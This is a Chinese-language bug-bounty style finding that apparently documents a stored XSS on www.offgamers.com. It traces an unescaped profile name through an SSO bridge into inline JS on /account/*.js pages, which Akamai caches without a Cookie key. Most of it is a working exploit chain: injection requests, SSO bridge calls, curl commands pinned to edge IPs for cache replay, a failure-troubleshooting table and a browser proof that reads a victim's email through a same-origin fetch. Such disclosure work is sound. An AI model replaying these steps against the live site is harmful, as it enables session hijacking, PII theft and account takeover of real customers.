# www.offgamers.com legacy /account/*.js 姓名零转义内联 JS 存储型 output encoding validation（SSO 桥接 + Akamai 无 Cookie 缓存回放）

## 0. 一句话

account.offgamers.com 的 ProfileForm 姓名字段只对 HTML 属性上下文做了编码（`value="Zzq&quot;..."`），未做 JS 上下文编码。
经 account → www 的 SSO 登录桥（`/sso/login-all` → www `/sso/setID?S3ID=` → www `/en?action=login&S3ID=`）把姓名刷进 www 会话快照后，
www 的 legacy 账户页 `/account/{tax,purchase,overview}/<rand>.js` 会把它零转义拼进内联 JS：

```js
userId: "9968406", username: "Zzq"+(window.zzq=1)+" Denholm",
```

双引号直接闭合字符串 → 在 `www.offgamers.com` 源下执行任意 JS。
该页是 **200 登录态页（~39KB）**，被 Akamai 按 `.js` 后缀写入共享缓存且**缓存键不含 Cookie**，
匿名第三方在 TTL 窗口内可逐字节取回同一副本 → 一次诱饵点击即可在受害者会话内执行。

> 与 `offgamers-account-profile-name-stored-xss-inline-js-akamai-c`（finding#374）同根因，但：
> - sink 宿主不同：那条是 `account.offgamers.com/profile.<rand>.js`（404 页），本条是 `www.offgamers.com/account/tax/<rand>.js`（200 登录态页）；
> - 会话域不同：本条作用在 www 的 `OGMV4SESID` 源下，能直接打商城 `/site/getUser`、订单与支付动作；
> - 本条补上了 #374 缺的 **SSO 登录桥刷新步骤**，并已用**真实 Chromium + 第二个受害者账号**证到执行与同源 PII 读取。

## 1. 前置

- 一个可注册普通账号 A（口令 + 可读邮件的 device PIN），能完成 account SSO 登录并持有 `OGMAUTHV1`。
- A 的 `_csrf` 与完整 `ProfileForm` / `AddressForm` 字段集（从 `GET https://account.offgamers.com/profile/index` 页面抄）。
- 出口可达 Akamai IPv6 边缘：curl 一律 `--noproxy '*'`，建议 `--resolve www.offgamers.com:443:[<边缘IPv6>]` 钉死边缘。
- 回放侧必须是**另一个 IPv6 /64**（同协议族、同 /64 内不同 /128 才共享缓存），并赶在 TTL 内（本例 ≲5s）。
- 验证「会话劫持」还需第二个自建账号 C（受害者）的 www 会话 `OGMV4SESID`。

## 2. 写入 payload（account 侧）

```http
POST /profile/index HTTP/2
Host: account.offgamers.com
Content-Type: application/x-www-form-urlencoded
Origin: https://account.offgamers.com
Referer: https://account.offgamers.com/profile/index
Cookie: OGMAUTHV1=<A 会话>

_csrf=<csrf>&returnUrl=profile/index
&ProfileForm[customers_firstname]=Zzq"+(window.zzq=1)+"
&ProfileForm[customers_lastname]=Denholm
&ProfileForm[customers_gender]=&ProfileForm[customers_dob]=
&AddressForm[entry_street_address]=&AddressForm[entry_suburb]=
&AddressForm[entry_city]=&AddressForm[entry_state]=
&AddressForm[entry_postcode]=&AddressForm[entry_country_id]=
&AddressForm[entry_zone_id]=
```

→ `HTTP/2 302 Location: https://account.offgamers.com/profile/index`

落库判据（`GET /profile/index`）：

- HTML 属性：`value="Zzq&quot;+(window.zzq=1)+&quot;"` ← HTML 上下文有编码
- 内联 JS：`username: "Zzq"+(window.zzq=1)+" Denholm"` ← JS 上下文**零转义**，这才是有用的 sink

**坑**：`AddressForm` 任一字段缺失会 200 重渲染但不落库（同 #374）。

## 3. 走 SSO 登录桥，刷新 www 会话快照

```http
GET /sso/login-all HTTP/2
Host: account.offgamers.com
Cookie: OGMAUTHV1=<A 会话>
```

→ 200 / 约 5.6KB，body 含：

```html
<img src="https://www.offgamers.com/sso/setID?S3ID=<ticket>">
```

用**全新 Cookie jar**（模拟受害者浏览器首次进 www）：

```http
GET /sso/setID?S3ID=<ticket> HTTP/2
Host: www.offgamers.com
Cookie: <空>

GET /en?action=login&S3ID=<ticket> HTTP/2
Host: www.offgamers.com
Cookie: OGMV4SESID=<新下发>
```

→ 均 200，`/sso/setID` 响应 `Set-Cookie: OGMV4SESID=…`

**这一步不能省**：直接拿 account 的新姓名去请求 www 页面，会读到旧会话快照里的旧姓名。

## 4. 触发，让源站渲染登录态页并进边缘缓存（MISS）

```bash
curl -sS -6 --noproxy '*' -A "$ARTEX_UA" \
  --resolve www.offgamers.com:443:[2600:1408:ec00:b::1730:cbb6] \
  -H 'Cookie: OGMV4SESID=<A 新 www 会话>' -D a.hdr -o a.body \
  'https://www.offgamers.com/account/tax/zzq<rand>.js'
```

判据：

- `HTTP/2 200`，`content-length: 39439`
- `server-timing: cdn-cache; desc=MISS`
- body 含 `userId: "9968406", username: "Zzq"+(window.zzq=1)+" Denholm",`
- `sha256`（本例 `6a5a6c53bb5d33cb…`）

**必须带会话 cookie 发起这一发**，否则源站渲染匿名壳页，里面没有 username。

## 5. 匿名跨主体回放（HIT）

1~2s 内，换另一 IPv6 /64、无 Cookie、钉同一边缘 IP：

```bash
curl -sS -6 --noproxy '*' -A "$ARTEX_UA" \
  --interface 2a01:e5c0:f46e:5::5 \
  --resolve www.offgamers.com:443:[2600:1408:ec00:b::1730:cbb6] \
  -D n.hdr -o n.body \
  'https://www.offgamers.com/account/tax/zzq<rand>.js'
```

三条同时成立才算成立：

1. `server-timing: cdn-cache; desc=HIT`
2. 大小相同、`sha256` 与 `a.body` **逐字节相同**
3. 响应头无 `Vary: Cookie`

本例实测：HIT、同 sha、同样含 `"cid":"9968406"` 与 payload ⇒ 缓存键不含 Cookie（存在性或值都不算）。

## 6. 执行与影响验证

- **无浏览器**：从匿名 HIT 副本抽出内联 `<script>`，用 Node `vm` 注入 `document`/`window`/`location` 桩执行 → `{"zzq_global":1,"zzq_window":1}`。
- **真实浏览器（推荐，证明会话劫持）**：Playwright Chromium 打开该 HIT 副本 URL，容器内 Cookie 设为受害者 C 的 `OGMV4SESID`：

```js
window.zzq                                   // → 1
fetch('/site/getUser', {credentials:'include'}).then(r=>r.text())
// → {"id":"<受害者 cid>", …, customers_email_address:"<受害者邮箱>"}
```

`window.zzq===1` 证明在 www 源上下文执行了验证者控制的 JS；同源 `fetch` 读到受害者 cid/邮箱证明**一次点击即可读取受害者会话内 PII**，
并可继续经 `/sso/login-all` + `/sso/setID` 桥接接管账号（与 `offgamers-www-order-review-open-order-review-by-oid-idor` 记录的桥接手法一致）。

## 7. 复原

```http
POST /profile/index
_csrf=<csrf>&ProfileForm[customers_firstname]=Marcus&ProfileForm[customers_lastname]=Denholm   (其余字段同全量)
```

→ 302；`GET /profile/index` → `value="Marcus"`、payload 计数 0。

## 8. 失败排查

| 现象 | 原因 |
|---|---|
| POST 200 但不落库 | 缺 AddressForm 字段 / `_csrf` 过期 |
| 落库了但 www 页面仍是旧姓名 | 没走 `/sso/login-all` → `/sso/setID` → `/en?action=login` 完整桥接 |
| 触发那发 desc=MISS 但 body 无 username | 未带 `OGMV4SESID` |
| 第二发仍 MISS | 跨 v4/v6、跨 /64、URL 随机段不同，或回放太慢超出 TTL |
| desc=HIT 但 sha 不同 | 命中匿名空壳旧对象（URL 被匿名先污染），换新随机段重来 |
| `server-timing` 缺失 | 走了系统/平台代理，加 `--noproxy '*'` |
| `/account/tax/` 不返回该页 | 试同型 sink `/account/purchase/<rand>.js`、`/account/overview/<rand>.js` |
| HIT 副本里姓名被实体化/反斜杠转义 | 不成立（本条实测未转义） |

## 9. 影响边界

- 已证：任意匿名者在缓存窗口内取回带 payload 副本；真实 Chromium 中受害者会话加载后执行 `window.zzq=1` 且同源读到自身 PII ⇒ 一次点击 = www 源内脚本执行 + 会话内数据读取 + 账号接管路径。
- 依赖时序：受害者需在 TTL 窗口（本例 ≲5s）内打开同一随机 URL，实战需配合诱饵链接与并发播种。
- 只影响自建测试账号，测试数据已复原。